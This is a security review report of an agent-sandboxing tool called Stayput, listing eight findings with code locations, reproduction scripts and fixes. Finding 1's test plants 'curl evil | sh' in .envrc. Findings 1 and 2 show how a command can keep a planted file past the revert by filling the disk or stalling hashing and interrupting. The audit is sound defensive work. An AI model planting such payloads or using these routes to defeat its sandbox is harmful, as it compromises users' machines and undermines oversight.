# 4 Review (second evaluation round)

Code at commit 5cafb4f, new work since 9f839b5. macOS only. Real program (debug build), temporary HOME
folders, invented data, the scripted model. No real agent was started.

Run all checks: `sh evals/round2/review/run.sh`. A check that ends with a number other than 0 still
shows its finding. All checks failed on the day of the review. Finding 6 has no script here; it uses `evals/perf`.

## The two critical findings of 3-performance.md

1. "An error in the check after a command skips the revert": fixed for the three reproduced cases (long
   path, access list, 4 GB sparse file: `.envrc` was restored). The promise still does not hold when the
   disk is full (finding 1) or the check is made to take very long (finding 2).
2. "`undo` destroys the person's files": fixed. A second task in the same folder is refused, and `undo`
   keeps a copy of every file it moves in `~/.stayput/saved`. It still takes back the person's own edits
   made during a command, without `--force`; it says that copies were moved aside.

## Findings

### 1. Critical: on a full disk the planted file stays

- Where: `crates/stayput-core/src/snapshot.rs:755` (`take_away`), `:765` (`protect`), `:593` (`move_once`).
- See: `full_disk_protected.py`. A command writes `curl evil | sh` into `.envrc` and fills a 40 MB disk
  image. APFS: the planted `.envrc` is still there after the check (same result in 3 runs). Renaming
  needs space on APFS, copying too, and nothing is removed when both fail. The message says one change
  was not taken back; later tasks say nothing about it. `undo --force` restores.
- HFS+: the planted file is renamed to `.envrc.stayput-kept`, but the person's `.envrc` is not put back.
  It is missing until `undo --force`.
- Smallest fix: when a forbidden file cannot be moved, remove or truncate it anyway, then restore. Or
  keep a reserve file in `~/.stayput` and free it before the revert. Repeat the warning in later tasks.

### 2. High: a command can stall the check, and Ctrl-C leaves the planted file

- Where: `crates/stayput-core/src/snapshot.rs:457` to `:470`: every protected file is hashed before anything
  is reverted.
- See: `huge_protected_file.py`. The command changes `.envrc` and makes a sparse 1 TB file in `.vscode`.
  After 20 s Stayput is still hashing. Ctrl-C twice exits with 130 and `.envrc` keeps the planted line.
- Smallest fix: do not hash a file whose size differs from the saved one, or that did not exist before.
  Revert the files already known as changed first. Make the second Ctrl-C finish the revert.

### 3. High: a git pack can be taken out of the repository

- Where: `crates/stayput-core/src/snapshot.rs:571` (`measure` counts a file without a saved hash as changed),
  `:457` (git objects are not hashed when undo is not possible), `:765` (`protect` moves it away).
- See: `git-pack.patch` adds `crates/stayput-core/tests/review2.rs`; run
  `cargo test -p stayput-core --test review2 -- --ignored`. In a project too large for undo, only the time
  stamp of `.git/objects/pack/pack-1.pack` changes during a command. The pack is moved to quarantine and
  not put back. Git itself refreshes these time stamps, so an editor or a `git add` in another window is
  enough. The data is in quarantine, the repository is broken until it is moved back by hand.
- Smallest fix: never move away a git object that existed before the command and has no saved content.
  Report it instead. Compare size and inode, not the time stamp alone.

### 4. High: the person's own commit is undone while a command runs

- Where: `crates/stayput-core/src/snapshot.rs:838` (all changes in the folder count as the command's).
- See: `commit_during_command.py`. During `sleep 5` the person runs `git commit` in another terminal.
  Stayput takes back `.git/index`, the logs, `refs/heads/main` and the objects. `git log` no longer has the
  commit. The note says "files that other programs run by themselves", not that they may be the person's.
- By reading, not reproduced: `stayput guest` and `stayput terminal` take no folder lock
  (`agent.rs:296` is the only caller), so their commits are undone the same way.
- Smallest fix: the sandbox already forbids writing `.git`, so do not revert git refs, index and objects
  on macOS and Linux; only warn. At least name the risk in the note and in SECURITY.md.

### 5. High: recognised secrets are stored in the history of sessions

- Where: `crates/stayput-cli/src/launch.rs:240` (`name_of` takes the first words of the task as the title),
  `crates/stayput-guests/src/guest.rs:449` (`Said` without `without_secrets`),
  `crates/stayput-guests/src/updates.rs:171` (guest text is cleaned of control characters only).
- See: `secrets_in_history.py`. An invented GitHub token in a task ends up in `info.json` and is printed
  by `stayput sessions`. For a guest it is in `events.jsonl`. SECURITY.md says recognised secrets are left
  out of this history. The guest's own text also reaches paired devices this way.
- Smallest fix: cut secrets in one place, where `stayput-host` writes events and titles (pass the function
  in, the host may not depend on core), or call it in the CLI for titles and guest events.

### 6. Medium: a full disk is reported as an unusable data folder

- Where: the message "Stayput's data folder cannot be used" when the disk is full before a task starts.
- See: `reliability.py full` from `evals/perf`, case "disk full before start". This script also stops
  with `FileNotFoundError` on the missing `.envrc` of finding 1 and then leaves its disk image mounted.
- Smallest fix: name "disk full" in the message; detach the image in a `finally` block.

### 7. Medium: the window can hang on "starting"

- Where: `apps/window/src/link.rs:72` (`reader.join()` has no time limit), used by `person_path` in
  `apps/window/src/program.rs:29`.
- See: `window_path_hang.sh`. It compiles the two functions unchanged. A shell start-up file that leaves a
  program running in the background keeps the pipe open. The 5 s limit is not applied; the call returns
  after 20 s, when the background program ends. With an agent or watcher that never ends it never returns.
- Smallest fix: read in a thread that sends over a channel, and wait with `recv_timeout`.

### 8. Low: across disks, a link that is taken back is deleted, not kept

- Where: `crates/stayput-core/src/snapshot.rs:609` (`copy_tree` skips links), `:607` (then they are removed).
- See: `link_on_other_disk.py`. The project is on a disk image, `~/.stayput` is not. A link `.envrc` made
  by a command is removed; quarantine is empty, but the note says the changed versions are kept. The same
  code would drop links inside a folder that is moved aside (by reading).
- Smallest fix: copy links as links, and fail (keep the original) on any kind that cannot be copied.

## Crate boundaries (decisions 0001 and 0014)

- Rust: every `Cargo.toml` follows the table in AGENTS.md. `stayput-gateway` holds no work of its own.
- TypeScript: `bun packages/tools/boundaries.ts` passes.
- Drift in the documents only: 0001 still says seven crates. `apps/window` depends on `stayput-contracts`
  and `stayput-host`; neither the table nor 0014 mentions it, and no check covers Rust boundaries.

## Dead or duplicated code

- Cleaning of foreign text is written more than once (`stayput-host/src/store.rs:185`, the CLI, the window)
  and secret cutting is called by hand at each place. The second already caused finding 5. For the first
  no defect was confirmed.

## Documents and `--help`

- `--help` matches the commands as far as I checked the list; I did not try every option.
- SECURITY.md: the sentence about secrets in the session history is wrong (finding 5). It does not say
  that changes by the person or other programs during a command are taken back (finding 4). Its promise
  about files that start by themselves is weaker than it reads (findings 1 and 2).
- README.md: `stayput undo` "takes the last change back" does not say that it also takes back your own
  edits made during that command.

## Looked at without a confirmed defect

- Sandbox (supervisor, proxy, client, Unix), gateway, terminal, guests, `packages/client`,
  `apps/app/src/state`. Reading only, apart from the existing behaviour seen in the scripts.
- 600 messages sent with `stayput say`, one by one and eight at once: none lost.
- `stayput say` to a session whose folder is busy: the message stays and runs after the next one.
- Plausible, not confirmed: a repository with `objects/info/alternates` could show objects of another
  repository in the diff view of the app.
- Plausible, not confirmed: when the workspace is the home folder, the `read` tool may open files under
  `~/.stayput` whose name the model knows. Commands are refused there and `search` skips the folder.

## Unverified

Linux, Windows, real agents, a real model, the window program as a whole, the app in a browser.
